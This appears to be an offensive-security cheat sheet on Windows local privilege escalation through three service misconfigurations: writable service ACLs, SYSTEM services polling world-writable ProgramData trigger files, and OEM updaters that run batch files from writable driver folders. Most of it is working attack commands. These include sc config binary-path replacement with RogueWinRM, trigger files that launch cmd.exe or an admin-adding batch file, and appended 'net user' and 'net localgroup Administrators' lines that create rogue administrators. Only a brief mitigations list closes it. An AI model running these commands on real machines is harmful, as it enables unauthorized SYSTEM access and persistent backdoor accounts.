# Windows Privileged Service Misconfiguration LPE

Three patterns: weak service ACLs granting `SERVICE_CHANGE_CONFIG` to unprivileged users → binary path replacement; SYSTEM services polling world-writable trigger files in `ProgramData` dirs → arbitrary exec injection; OEM update utilities extracting to Authenticated Users-writable dirs + executing batch files → batch file modification.

## Indicators

- Services granting `SERVICE_CHANGE_CONFIG` to `Users`/`Authenticated Users` (`accesschk.exe`)
- SYSTEM services w/ file polling in `C:\ProgramData\<vendor>\` (`icacls` shows `BUILTIN\Users:(W)` or `Everyone:(W)`)
- OEM update utilities extracting to `C:\DRIVERS\` w/ inherited Modify for Authenticated Users
- Batch files in user-writable dirs executed by elevated processes
- Procmon: repeated `CreateFile` w/ `NAME NOT FOUND` on paths under ProgramData

---

## Variant 1: Service ACL Misconfiguration + RogueWinRM Escalation

```cmd
REM Enumerate services where Users can modify config
accesschk.exe -cwv "Users" * | findstr /i "SERVICE_CHANGE_CONFIG"
sc qc <ServiceName>
reg query "HKLM\System\CurrentControlSet\Services\<servicename>" /v "ImagePath"

REM Replace binary path (space after binPath= required)
sc config <ServiceName> binPath= "D:\Exploit-Dev\RogueWinRm\RogueWinRm.exe -p D:\Exploit-Dev\batfile.bat"

REM Payload batch: write to SYSTEM-only dir
echo "Creating a file as system" > c:\windows\system32\file_created_from_batfile.txt

sc stop <ServiceName>
sc start <ServiceName>
REM Service fails to start but payload executes before SCM kills it

netstat -ano | findstr 5985  REM Verify 5985 free (required for RogueWinRM)

sc config <ServiceName> binPath= "<original_binary_path>"  REM Restore
sc sdshow <ServiceName>  REM Raw SDDL for deeper ACL analysis
```

If service runs as Local Service not LocalSystem → secondary step: RogueWinRM, PrintSpoofer, or GodPotato.

---

## Variant 2: Privileged Service File Polling — World-Writable ProgramData Config

SYSTEM service polls path under `C:\ProgramData\<vendor>\` for trigger config file → reads exec path from file → launches binary as SYSTEM → deletes trigger file.

Chain: world-writable trigger dir + no binary signature validation + SYSTEM polling.

Discovery via Procmon: filter `User=SYSTEM`, `Path contains ProgramData`, `Operation=CreateFile`, `Result=NAME NOT FOUND`.

```cmd
wmic service where "StartMode='Auto' and StartName='LocalSystem'" get Name,PathName,StartName
icacls "C:\ProgramData\*" /T /C 2>nul | findstr /i "BUILTIN\\Users:(W) Everyone:(W)"
sc qc <UpdateServiceName>
icacls "C:\ProgramData\<vendor>\<product>\"

REM Create trigger file (pipe-delimited: <username>|advertise|<path>)
echo jsmith|advertise|C:\Windows\System32\cmd.exe > "C:\ProgramData\<vendor>\<product>\MajorUpgrade.config"
echo jsmith|advertise|C:\Users\Public\addadmin.bat > "C:\ProgramData\<vendor>\<product>\MajorUpgrade.config"

sc start <UpdateServiceName>
REM Metasploit: use exploits/windows/local/plantronics_hub_spokesupdateservice_privesc
```

---

## Variant 3: OEM Update Batch File Hijack via Writable Driver Directory

OEM update utility: creates temp admin user (`<vendor>_tmp_XXXXXXXX`), extracts drivers to `C:\DRIVERS\<peripheral>\`, executes `.bat` file from that dir under temp admin. Dir inherits Authenticated Users Modify (`(I)(M)`). No batch file integrity/signature check.

```powershell
dir "C:\Program Files (x86)\*\System Update" /s /b 2>nul
icacls "C:\DRIVERS" /T 2>nul | findstr /i "Authenticated Users"
dir "C:\DRIVERS\*.bat" /s /b 2>nul
icacls "C:\DRIVERS\<Peripheral_Driver_Name>\"  # Expect: NT AUTHORITY\Authenticated Users:(I)(M)

echo "net user /add InsertedUser S3kur.Password.Here.123" >> "C:\DRIVERS\<Peripheral_Driver_Name>\DriverInstallerScript.bat"
echo "net localgroup Administrators InsertedUser /add" >> "C:\DRIVERS\<Peripheral_Driver_Name>\DriverInstallerScript.bat"
echo "net localgroup Administrators %USERNAME% /add" >> "C:\DRIVERS\<Peripheral_Driver_Name>\DriverInstallerScript.bat"

cd "C:\Program Files (x86)\<Vendor>\System Update"
.\ConfigService.exe start
.\TvsuCommandLauncher.exe 5
REM Verify: Event ID 4688 showing DriverInstallerScript.bat execution under <vendor>_tmp_<random>
```

```powershell
# Generalized discovery: writable dirs w/ .bat files
$paths = @("C:\DRIVERS", "C:\Temp", "C:\ProgramData")
foreach ($p in $paths) {
    if (Test-Path $p) {
        Get-ChildItem -Path $p -Recurse -Filter "*.bat" -ErrorAction SilentlyContinue |
        ForEach-Object {
            $acl = Get-Acl $_.DirectoryName
            $acl.Access | Where-Object {
                $_.IdentityReference -match "Authenticated Users|Everyone|BUILTIN\\Users" -and
                $_.FileSystemRights -match "Modify|FullControl|Write"
            } | ForEach-Object {
                Write-Output "WRITABLE BAT: $($_.Path) — $($_.IdentityReference): $($_.FileSystemRights)"
            }
        }
    }
}
```

---

## Validation

```cmd
REM Variant 1
accesschk.exe -cwv "Users" * | findstr /i "SERVICE_CHANGE_CONFIG"

REM Variant 2
wmic service where "StartName='LocalSystem'" get Name,PathName
icacls "C:\ProgramData\*" /T /C 2>nul | findstr /i "Users:(W)"

REM Variant 3
icacls "C:\DRIVERS" /T 2>nul | findstr /i "Authenticated Users"
dir "C:\DRIVERS\*.bat" /s /b 2>nul

REM POC
echo confirmed > C:\Windows\System32\pwned.txt
net localgroup Administrators
```

---

## Key Takeaways

- Service ACL misconfigs granting `SERVICE_CHANGE_CONFIG` to `Users` common in OEM pre-installed software (eye-tracking, webcam managers, audio enhancement, hw monitoring)
- LocalSystem → immediate SYSTEM; Local Service → secondary step (RogueWinRM/PrintSpoofer/GodPotato) — verify before crafting payload
- World-writable ProgramData dirs recurring pattern in auto-update/peripheral mgmt software; no code signing on polled config = critical flaw
- OEM batch file pattern stealthy: temp admin may not be cleaned up; vendor-prefixed accounts frequently excluded from monitoring alerts
- Mitigations: restrict service ACLs to Administrators, harden ProgramData write perms, enforce code signing on executed artifacts, add path allowlisting in update services
